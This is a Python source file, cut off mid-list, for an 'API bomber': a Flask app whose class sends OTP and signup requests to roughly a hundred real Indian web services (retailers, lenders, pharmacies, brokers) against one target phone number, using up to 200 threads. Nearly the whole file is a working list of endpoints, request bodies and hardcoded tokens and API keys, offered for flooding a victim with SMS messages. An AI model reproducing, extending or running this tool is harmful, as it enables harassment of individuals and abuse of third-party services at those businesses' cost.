import os
import json
import time
import threading
import requests
from flask import Flask, request, jsonify
from concurrent.futures import ThreadPoolExecutor, as_completed

app = Flask(__name__)

# ==================== CONFIG ====================
TIMEOUT = 5
MAX_THREADS = 200
REQUEST_DELAY = 0.05

# ==================== API BOMBER CLASS ====================
class APIBomber:
    def __init__(self, phone):
        self.phone = phone
        self.masked_phone = "*******" + phone[-4:]
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 15; RMX3782 Build/AP3A.240617.008; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/149.0.7827.159 Mobile Safari/537.36'
        })
        # ========== ALL 260+ APIS CONFIGURATIONS ==========
        self.apis = [
            # ===== Splexxo =====
            {
                "name": "Splexxo",
                "url": "https://splexxo1-2api.vercel.app/bomb?phone={phone}&key=SPLEXXO",
                "method": "GET",
                "headers": {},
                "data": None
            },
            # ===== AgriEvolution =====
            {
                "name": "AgriEvolution",
                "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda p: {"mobile_number": p, "client_id": "kisan-app"}
            },
            # ===== Breeze =====
            {
                "name": "Breeze",
                "url": "https://api.breeze.in/session/start",
                "method": "POST",
                "headers": {"Content-Type": "application/json", "x-device-id": "A1pKVEDhlv66KLtoYsml3", "x-session-id": "MUUdODRfiL8xmwzhEpjN8"},
                "data": lambda p: {"phoneNumber": p, "authVerificationType": "otp", "device": {"id": "A1pKVEDhlv66KLtoYsml3", "platform": "Chrome", "type": "Desktop"}, "countryCode": "+91"}
            },
            # ===== Jockey =====
            {
                "name": "Jockey",
                "url": "https://www.jockey.in/apps/jotp/api/login/send-otp/+91{phone}?whatsapp=true",
                "method": "GET",
                "headers": {"accept": "*/*", "user-agent": "Mozilla/5.0", "origin": "https://www.jockey.in"},
                "data": None
            },
            # ===== GoKwik =====
            {
                "name": "GoKwik",
                "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "gk-merchant-id": "19g6im8srkz9y"},
                "data": lambda p: {"phone": p, "country": "IN"}
            },
            # ===== Redcliffe =====
            {
                "name": "Redcliffe",
                "url": "https://api.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=false",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone_number": p, "short": True, "country_code": "+91"}
            },
            # ===== PW Live =====
            {
                "name": "PW Live",
                "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "randomid": "42517571-2047-4b35-a6b9-c9b2687857f9"},
                "data": lambda p: {"mobile": p, "organizationId": "5eb393ee95fab7468a79d189"}
            },
            # ===== CityMall =====
            {
                "name": "CityMall",
                "url": "https://citymall.live/api/cl-user/auth/get-otp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/json"},
                "data": lambda p: {"phone_number": p}
            },
            # ===== Licious =====
            {
                "name": "Licious",
                "url": "https://www.licious.in/api/login/signup",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/json"},
                "data": lambda p: {"phone": p, "captcha_token": None}
            },
            # ===== Bisleri =====
            {
                "name": "Bisleri",
                "url": "https://apis.bisleri.com/send-otp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/json"},
                "data": lambda p: {"email": f"user{hash(p)%10000}@gmail.com", "mobile": p}
            },
            # ===== OYO =====
            {
                "name": "OYO",
                "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "text/plain;charset=UTF-8", "Cookie": "user_id=none; country_code=IN;"},
                "data": lambda p: {"phone": p, "country_code": "+91", "nod": 4}
            },
            # ===== BellaVita =====
            {
                "name": "BellaVita",
                "url": "https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber={phone}",
                "method": "GET",
                "headers": {"Accept": "*/*"},
                "data": None
            },
            # ===== Zoho =====
            {
                "name": "Zoho",
                "url": "https://store.zoho.com/api/v1/partner/affiliate/sendotp?mobilenumber=91{phone}&countrycode=IN",
                "method": "POST",
                "headers": {"Accept": "*/*"},
                "data": None
            },
            # ===== KPN Fresh =====
            {
                "name": "KPN Fresh",
                "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.0.3",
                "method": "POST",
                "headers": {"x-app-id": "32178bdd-a25d-477e-b8d5-60df92bc2587", "Content-Type": "application/json"},
                "data": lambda p: {"phone_number": {"country_code": "+91", "number": p}}
            },
            # ===== Aditya Birla =====
            {
                "name": "Aditya Birla",
                "url": "https://udyogplus.adityabirlacapital.com/api/msme/Form/GenerateOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"MobileNumber={p}&functionality=signup"
            },
            # ===== Muthoot =====
            {
                "name": "Muthoot",
                "url": "https://www.muthootfinance.com/smsapi.php",
                "method": "POST",
                "headers": {"content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: f"mobile={p}&pin=XjtYYEdhP0haXjo3"
            },
            # ===== GoPaySense =====
            {
                "name": "GoPaySense",
                "url": "https://api.gopaysense.com/users/otp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"phone": p}
            },
            # ===== IIFL =====
            {
                "name": "IIFL",
                "url": "https://www.iifl.com/personal-loans?_wrapper_format=html&ajax_form=1",
                "method": "POST",
                "headers": {"content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: f"apply_for=18&full_name=User&mobile_number={p}&terms_and_condition=1"
            },
            # ===== BankOpen =====
            {
                "name": "BankOpen",
                "url": "https://v2-api.bankopen.co/users/register/otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-api-version": "3.1"},
                "data": lambda p: {"username": p, "is_open_capital": 1}
            },
            # ===== Tata Capital =====
            {
                "name": "Tata Capital",
                "url": "https://retailonline.tatacapital.com/web/api/shaft/nli-otp/shaft-generate-otp/partner",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"header": {"authToken": "MTI4OjoxMDAwMDo6ZDBmN2I4MGNiODIyNWY2MWMyNzMzN2I3YmM0MmY0NmQ6OjZlZTdjYTcwNDkyMmZlOTE5MGVlMTFlZDNlYzQ2ZDVhOjpkdmJuR2t5QW5qUmV2OHV5UDdnVnEyQXdtL21HcUlCMUx2NVVYeG5lb2M0PQ==", "identifier": "nli"}, "body": {"mobileNumber": p}}
            },
            # ===== TradeIndia =====
            {
                "name": "TradeIndia",
                "url": "https://apis.tradeindia.com/app_login_api/login_app",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"mobile": f"+91{p}"}
            },
            # ===== Khatabook =====
            {
                "name": "Khatabook",
                "url": "https://api.khatabook.com/v1/auth/request-otp",
                "method": "POST",
                "headers": {"x-kb-app-name": "khatabook", "x-kb-app-version": "801800", "Content-Type": "application/json"},
                "data": lambda p: {"phone": p, "country_code": "+91", "app_signature": "wk+avHrHZf2"}
            },
            # ===== Orange Health =====
            {
                "name": "Orange Health",
                "url": "https://accounts.orangehealth.in/api/v1/user/otp/generate/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"mobile_number": p, "customer_auto_fetch_message": True}
            },
            # ===== JobHai =====
            {
                "name": "JobHai",
                "url": "https://api.jobhai.com/auth/jobseeker/v3/send_otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "device-id": "e97edd71-16a3-4835-8aab-c67cf5e21be1", "source": "WEB"},
                "data": lambda p: {"phone": p}
            },
            # ===== MConnect =====
            {
                "name": "MConnect",
                "url": "https://mconnect.isteer.co/mconnect/login",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "app_platform": "mvaahna"},
                "data": lambda p: {"mobile_number": f"+91{p}"}
            },
            # ===== AstroSage =====
            {
                "name": "AstroSage",
                "url": "https://varta.astrosage.com/sdk/registerAS?callback=myCallback&countrycode=91&phoneno={phone}&jsonpcall=1",
                "method": "GET",
                "headers": {"accept": "*/*"},
                "data": None
            },
            # ===== Spinny =====
            {
                "name": "Spinny",
                "url": "https://api.spinny.com/api/c/user/otp-request/v3/",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "platform": "web"},
                "data": lambda p: {"contact_number": p, "whatsapp": False, "code_len": 4}
            },
            # ===== Dream11 =====
            {
                "name": "Dream11",
                "url": "https://www.dream11.com/auth/passwordless/init",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "device": "pwa"},
                "data": lambda p: {"channel": "sms", "flow": "SIGNUP", "phoneNumber": p, "templateName": "default"}
            },
            # ===== MYMA =====
            {
                "name": "MYMA",
                "url": "https://portal.myma.in/custom-api/auth/generateotp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"countrycode": "+91", "mobile": f"91{p}", "is_otpgenerated": False, "app_version": "-1"}
            },
            # ===== Freedo =====
            {
                "name": "Freedo",
                "url": "https://api.freedo.rentals/customer/sendOtpForSignUp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "platform": "web", "x-channel": "WEB", "x-client-id": "FREEDO"},
                "data": lambda p: {"email_id": f"user{hash(p)%10000}@gmail.com", "first_name": "User", "mobile_number": p}
            },
            # ===== Cosmofeed =====
            {
                "name": "Cosmofeed",
                "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phoneNumber": p, "countryCode": "+91", "data": {"email": "user@gmail.com"}, "authScreen": "signup-screen"}
            },
            # ===== EvitalRX =====
            {
                "name": "EvitalRX",
                "url": "https://www.evitalrx.in:4000/v3/login/signup_sendotp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/json"},
                "data": lambda p: {"pharmacy_name": "pharma", "mobile": p, "email_id": f"user{hash(p)%10000}@gmail.com", "zip_code": "110086"}
            },
            # ===== QuickRide =====
            {
                "name": "QuickRide",
                "url": "https://pwa.getquickride.com/rideMgmt/probableuser/create/new",
                "method": "POST",
                "headers": {"APP-TOKEN": "s16-q9fz-jy3p-rk", "Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda p: f"contactNo={p}&countryCode=%2B91&appName=Quick%20Ride"
            },
            # ===== Clovia =====
            {
                "name": "Clovia",
                "url": "https://www.clovia.com/api/v4/signup/check-existing-user/?phone={phone}&isSignUp=true&is_otp=True",
                "method": "GET",
                "headers": {"accept": "application/json"},
                "data": None
            },
            # ===== KwikFix =====
            {
                "name": "KwikFix",
                "url": "https://admin.kwikfixauto.in/api/auth/signupotp/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone": p}
            },
            # ===== Brevistay =====
            {
                "name": "Brevistay",
                "url": "https://www.brevistay.com/cst/app-api/login",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "brevi-channel": "DESKTOP_WEB"},
                "data": lambda p: {"is_otp": 1, "is_password": 0, "mobile": p}
            },
            # ===== HourlyRooms =====
            {
                "name": "HourlyRooms",
                "url": "https://web-api.hourlyrooms.co.in/api/signup/sendphoneotp",
                "method": "POST",
                "headers": {"Accept": "*/*", "content-type": "application/json", "platform": "web-2.0.0"},
                "data": lambda p: {"phone": p}
            },
            # ===== MadrasMandi =====
            {
                "name": "MadrasMandi",
                "url": "https://api.madrasmandi.in/api/v1/auth/otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "multipart/form-data", "mm-device-type": "web"},
                "data": lambda p: f"phone=+91{p}&scope=client"
            },
            # ===== BharatLoan =====
            {
                "name": "BharatLoan",
                "url": "https://www.bharatloan.com/login-sbm",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"mobile={p}&current_page=login&is_existing_customer=2"
            },
            # ===== Pagarbook =====
            {
                "name": "Pagarbook",
                "url": "https://api.pagarbook.com/api/v5/auth/otp/request",
                "method": "POST",
                "headers": {"accept": "application/json", "appversioncode": "5268", "clientplatform": "WEB", "content-type": "application/json", "userrole": "EMPLOYER"},
                "data": lambda p: {"phone": p, "language": 1}
            },
            # ===== Vahak =====
            {
                "name": "Vahak",
                "url": "https://api.vahak.in/v1/u/o_w",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone_number": p, "scope": 0, "is_whatsapp": False}
            },
            # ===== Ixigo =====
            {
                "name": "Ixigo",
                "url": "https://www.ixigo.com/api/v5/oauth/dual/mobile/send-otp",
                "method": "POST",
                "headers": {"accept": "*/*", "apikey": "ixiweb\u00212$", "clientid": "ixiweb", "content-type": "application/x-www-form-urlencoded"},
                "data": lambda p: f"sixDigitOTP=true&prefix=%2B91&phone={p}"
            },
            # ===== 55Club =====
            {
                "name": "55Club",
                "url": "https://api.55clubapi.com/api/webapi/SmsVerifyCode",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone": f"91{p}", "codeType": 1, "language": 0}
            },
            # ===== Zerodha =====
            {
                "name": "Zerodha",
                "url": "https://zerodha.com/account/registration.php",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"mobile": p, "source": "zerodha", "partner_id": ""}
            },
            # ===== Aakash ANTHE =====
            {
                "name": "Aakash ANTHE",
                "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-client-id": "a6fbf1d2-27c3-46e1-b149-0380e506b763"},
                "data": lambda p: {"mobile_psid": p, "mobile_number": "", "activity_type": "aakash-myadmission"}
            },
            # ===== Testbook =====
            {
                "name": "Testbook",
                "url": "https://api.testbook.com/api/v2/mobile/signup?mobile={phone}&clientId=1117490662.1715447223",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-tb-client": "web,1.2"},
                "data": lambda p: {"firstVisitSource": {"type": "organic", "utm_source": "google", "utm_medium": "organic"}, "mobile": p, "signupDetails": {"page": "HomePage"}}
            },
            # ===== MediBuddy =====
            {
                "name": "MediBuddy",
                "url": "https://loginprod.medibuddy.in/unified-login/user/register",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"source": "medibuddyInWeb", "platform": "medibuddy", "phonenumber": p, "flow": "Retail-Login-Home-Flow"}
            },
            # ===== Beyoung =====
            {
                "name": "Beyoung",
                "url": "https://www.beyoung.in/api/sendOtp.json",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "access-token": "JQ0fUq6r6dhzJHRLSdn3J6kyzNXumrEM9gy+q8456XEsQISIKfb31Wiyx/VhM84NYcBLGRVjXeU4GqYWDAJpwQ=="},
                "data": lambda p: {"username": p, "username_type": "mobile", "service_type": 0}
            },
            # ===== Wrogn =====
            {
                "name": "Wrogn",
                "url": "https://omqkhavcch.execute-api.ap-south-1.amazonaws.com/simplyotplogin/v5/otp",
                "method": "POST",
                "headers": {"accept": "*/*", "action": "sendOTP", "content-type": "application/json", "shop_name": "wrogn-website.myshopify.com"},
                "data": lambda p: {"username": f"+91{p}", "type": "mobile", "domain": "wrogn.com"}
            },
            # ===== MedKart =====
            {
                "name": "MedKart",
                "url": "https://app.medkart.in/api/v1/auth/requestOTP",
                "method": "POST",
                "headers": {"accept": "application/json", "app-platform": "web", "content-type": "application/json"},
                "data": lambda p: {"mobile_no": p}
            },
            # ===== MamaEarth =====
            {
                "name": "MamaEarth",
                "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "isweb": "true"},
                "data": lambda p: {"mobile": p, "referralCode": ""}
            },
            # ===== Coverfox =====
            {
                "name": "Coverfox",
                "url": "https://www.coverfox.com/otp/send/",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: f"contact={p}"
            },
            # ===== WoodenStreet =====
            {
                "name": "WoodenStreet",
                "url": "https://www.woodenstreet.com/index.php?route=account/forgotten_popup",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: f"telephone={p}&pincode=110086&city=DELHI&state=DELHI&email=user@gmail.com"
            },
            # ===== GoMechanic =====
            {
                "name": "GoMechanic",
                "url": "https://gomechanic.app/api/v2/send_otp",
                "method": "POST",
                "headers": {"Authorization": "725ea1b774c3558a8ec01a8405334a6e50e1e822d9549d84b36a1d3bb9478a27", "Content-Type": "application/json"},
                "data": lambda p: {"number": p, "source": "website", "random_id": "K6z9b"}
            },
            # ===== LoveLocal =====
            {
                "name": "LoveLocal",
                "url": "https://homedeliverybackend.mpaani.com/auth/send-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "client-code": "vulpix", "content-type": "application/json"},
                "data": lambda p: {"phone_number": p, "role": "CUSTOMER"}
            },
            # ===== Tyreplex =====
            {
                "name": "Tyreplex",
                "url": "https://www.tyreplex.com/includes/ajax/gfend.php",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"perform_action=sendOTP&mobile_no={p}&action_type=order_login"
            },
            # ===== Moglix =====
            {
                "name": "Moglix",
                "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"email": "", "phone": p, "type": "p", "source": "signup"}
            },
            # ===== OxygenDigital =====
            {
                "name": "OxygenDigital",
                "url": "https://oxygendigitalshop.com/graphql",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"operationName": "sendRegistrationOtp", "variables": {"email_or_otp": f"+91{p}", "isResend": False}, "query": "mutation sendRegistrationOtp($token: String!, $email_or_otp: String!, $isResend: Boolean!) {\n  sendRegistrationOtp(token: $token, value: $email_or_otp, is_resend: $isResend)\n}\n"}
            },
            # ===== UpGrad =====
            {
                "name": "UpGrad",
                "url": "https://prod-auth-api.upgrad.com/apis/auth/v5/registration/phone",
                "method": "POST",
                "headers": {"accept": "application/json", "client": "web", "content-type": "application/json"},
                "data": lambda p: {"phoneNumber": f"+91{p}"}
            },
            # ===== PinkNBlu =====
            {
                "name": "PinkNBlu",
                "url": "http://www.pinknblu.com/v1/auth/generate/otp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"country_code=%2B91&phone={p}"
            },
            # ===== Udaan =====
            {
                "name": "Udaan",
                "url": "https://auth.udaan.com/api/otp/send?client_id=udaan-v2",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded", "x-app-id": "udaan-auth"},
                "data": lambda p: f"mobile={p}"
            },
            # ===== Xylem =====
            {
                "name": "Xylem",
                "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
                "method": "POST",
                "headers": {"Accept": "application/json", "Authorization": "Bearer", "Content-Type": "application/json", "client-id": "64254d66be2a390018e6d348", "client-type": "WEB"},
                "data": lambda p: {"mobile": p, "countryCode": "+91", "firstName": "User"}
            },
            # ===== NoBroker =====
            {
                "name": "NoBroker",
                "url": "https://www.nobroker.in/api/v1/account/user/otp/send?otpM=true",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded"},
                "data": lambda p: f"phone=%2B91{p}"
            },
            # ===== Vidyakul =====
            {
                "name": "Vidyakul",
                "url": "https://vidyakul.com/signup-otp/send",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: f"phone={p}"
            },
            # ===== WoodenStreet Register =====
            {
                "name": "WoodenStreet Register",
                "url": "https://api.woodenstreet.com/api/v1/register",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"firstname": "User", "email": f"user{hash(p)%10000}@gmail.com", "telephone": p, "password": "pass@123", "pincode": "110001"}
            },
            # ===== Vedantu =====
            {
                "name": "Vedantu",
                "url": "https://user.vedantu.com/user/preLoginVerification",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"phoneCode": "+91", "phoneNumber": p, "sType": "VEDANTU_F_7_N", "version": 2, "whatsappCommunicationEnabled": False}
            },
            # ===== Spotify =====
            {
                "name": "Spotify",
                "url": "https://accounts.spotify.com/api/v1/login/phone",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/x-www-form-urlencoded"},
                "data": lambda p: f"phonenumber=%2B91{p}&version=2"
            },
            # ===== Unacademy =====
            {
                "name": "Unacademy",
                "url": "https://unacademy.com/api/v3/user/user_check/?enable-email=true",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-platform": "0"},
                "data": lambda p: {"phone": p, "country_code": "IN", "otp_type": 1, "send_otp": True}
            },
            # ===== Myntra =====
            {
                "name": "Myntra",
                "url": "https://www.myntra.com/gateway/v1/auth/getotp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-myntraweb": "Yes"},
                "data": lambda p: {"phoneNumber": p, "signup": "ONECLICK"}
            },
            # ===== Meesho =====
            {
                "name": "Meesho",
                "url": "https://www.meesho.com/api/v1/user/login/request-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "meesho-iso-country-code": "IN"},
                "data": lambda p: {"phone_number": p}
            },
            # ===== Flipkart =====
            {
                "name": "Flipkart",
                "url": "https://2.rome.api.flipkart.com/api/7/user/otp/generate",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"loginId": f"+91{p}"}
            },
            # ===== PW Store =====
            {
                "name": "PW Store",
                "url": "https://api.penpencil.co/v1/users/get-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "client": "hasura", "client_type": "WEB", "suborgid": "SUB-PWST002"},
                "data": lambda p: {"username": p, "countryCode": "+91", "organizationId": "5eb393ee95fab7468a79d189"}
            },
            # ===== HDFC Ergo =====
            {
                "name": "HDFC Ergo",
                "url": "https://here.co.in/users/v1/customer-portal/send-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-api-client": "Website"},
                "data": lambda p: {"mobile": p, "source": "sms"}
            },
            # ===== AstroTalk =====
            {
                "name": "AstroTalk",
                "url": "https://api.prod.astrotalk.in/AstroTalk/v2/login/user/mobile-otp-login",
                "method": "POST",
                "headers": {"accept": "application/json"},
                "data": lambda p: {"countryCode": "91", "isCall": "false", "appId": "4", "businessId": "1", "mobile": p}
            },
            # ===== AstroYogi =====
            {
                "name": "AstroYogi",
                "url": "https://chang.astroyogi.com/api/UserAccountV2/WebGenerateOtpV3",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"PhoneNumber": p, "PhoneCode": "91", "Domain": "Web", "CountryId": "IN"}
            },
            # ===== BigBasket =====
            {
                "name": "BigBasket",
                "url": "https://www.bigbasket.com/member-tdl/v3/member/otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-channel": "BB-WEB", "x-caller": "Monster-SVC"},
                "data": lambda p: {"identifier": p, "referrer": "unified_login"}
            },
            # ===== Naaptol =====
            {
                "name": "Naaptol",
                "url": "https://www.naaptol.com/faces/jsp/ajax/ajax.jsp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: {"actionname": "checkMobileUserExistsForTvApp", "mobile": p}
            },
            # ===== IndiaMart =====
            {
                "name": "IndiaMart",
                "url": "https://m.indiamart.com/ajaxrequest/identified/common/login",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"ph_code": "91", "use": p}
            },
            # ===== Ajio =====
            {
                "name": "Ajio",
                "url": "https://login.web.ajio.com/api/auth/signupSendOTP",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"firstName": "User", "genderType": "Male", "login": "user@gmail.com", "mobileNumber": p, "requestType": "SENDOTP"}
            },
            # ===== Reliance Retail =====
            {
                "name": "Reliance Retail",
                "url": "https://api.account.relianceretail.com/service/application/retail-auth/v2.0/send-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"mobile": p}
            },
            # ===== Snapdeal =====
            {
                "name": "Snapdeal",
                "url": "https://www.snapdeal.com/isUserExists",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-requested-with": "XMLHttpRequest"},
                "data": lambda p: {"userName": p}
            },
            # ===== 1mg =====
            {
                "name": "1mg",
                "url": "https://www.1mg.com/pwa-dweb-api/auth/create_token",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-access-key": "1mg_client_access_key", "x-platform": "desktop-0.0.1"},
                "data": lambda p: {"phone": p}
            },
            # ===== Apollo Pharmacy =====
            {
                "name": "Apollo Pharmacy",
                "url": "https://apigateway.apollo247.in/auth-service/generateOtp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-app-os": "web"},
                "data": lambda p: {"loginType": "PATIENT", "mobileNumber": f"+91{p}"}
            },
            # ===== Blinkit =====
            {
                "name": "Blinkit",
                "url": "https://blinkit.com/v2/accounts/",
                "method": "POST",
                "headers": {"accept": "*/*", "app_client": "consumer_web", "content-type": "application/x-www-form-urlencoded", "platform": "mobile_web"},
                "data": lambda p: {"user_phone": p}
            },
            # ===== CityMall Web =====
            {
                "name": "CityMall Web",
                "url": "https://citymall.live/web-api/auth/send-otp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone_number": p}
            },
            # ===== Apna =====
            {
                "name": "Apna",
                "url": "https://production.apna.co/api/userprofile/v1/otp/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"phone_number": f"91{p}", "retries": 0, "hash_type": "employer", "source": "employer"}
            },
            # ===== Aakash iACST =====
            {
                "name": "Aakash iACST",
                "url": "https://antheapi.aakash.ac.in/examapi/generate_register_otp?mobile={phone}&exam_type=iACST",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": None
            },
            # ===== Lenskart =====
            {
                "name": "Lenskart",
                "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-api-client": "desktop"},
                "data": lambda p: {"phoneCode": "+91", "telephone": p}
            },
            # ===== IMO =====
            {
                "name": "IMO",
                "url": "https://dv02djmdl0r3o.cloudfront.net/json?uri=26350&aid=62",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"userId": p, "country_code": "en-GB"}
            },
            # ===== Shopsy =====
            {
                "name": "Shopsy",
                "url": "https://www.shopsy.in/1.rome/api/1/action/view",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-partner-context": '{"source":"reseller"}'},
                "data": lambda p: {"actionRequestContext": {"loginIdPrefix": "+91", "loginId": p}}
            },
            # ===== Smytten =====
            {
                "name": "Smytten",
                "url": "https://route.smytten.com/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "request_type": "web"},
                "data": lambda p: {"guest_user_access": True, "value": p}
            },
            # ===== OLX =====
            {
                "name": "OLX",
                "url": "https://www.olx.in/api/auth/authenticate?lang=en-IN",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"grantType": "phone", "phone": f"+91{p}", "language": "en-IN"}
            },
            # ===== Upstox =====
            {
                "name": "Upstox",
                "url": "https://service.upstox.com/login/open/v9/auth/1fa/otp/generate",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"data": {"mobileNumber": p}}
            },
            # ===== PolicyBazaar =====
            {
                "name": "PolicyBazaar",
                "url": "https://myaccount.policybazaar.com/myacc/login/generateToken",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "x-client-source": "PBHOME_MYACC"},
                "data": lambda p: {"source": "MYACC", "MobileNo": p}
            },
            # ===== 5Paisa =====
            {
                "name": "5Paisa",
                "url": "https://kycapi.5paisa.com/auth/otp/generate",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"loginType": "SMS", "mobileNo": p, "appSource": "NEWWEB"}
            },
            # ===== BookMyShow =====
            {
                "name": "BookMyShow",
                "url": "https://in.bookmyshow.com/api/members/otp/send",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-app-code": "WEB"},
                "data": lambda p: {"channel": "phone", "subChannel": "sms", "details": {"phone": p, "isdCountryCode": "IN", "isdCode": "+91"}}
            },
            # ===== MakeMyTrip =====
            {
                "name": "MakeMyTrip",
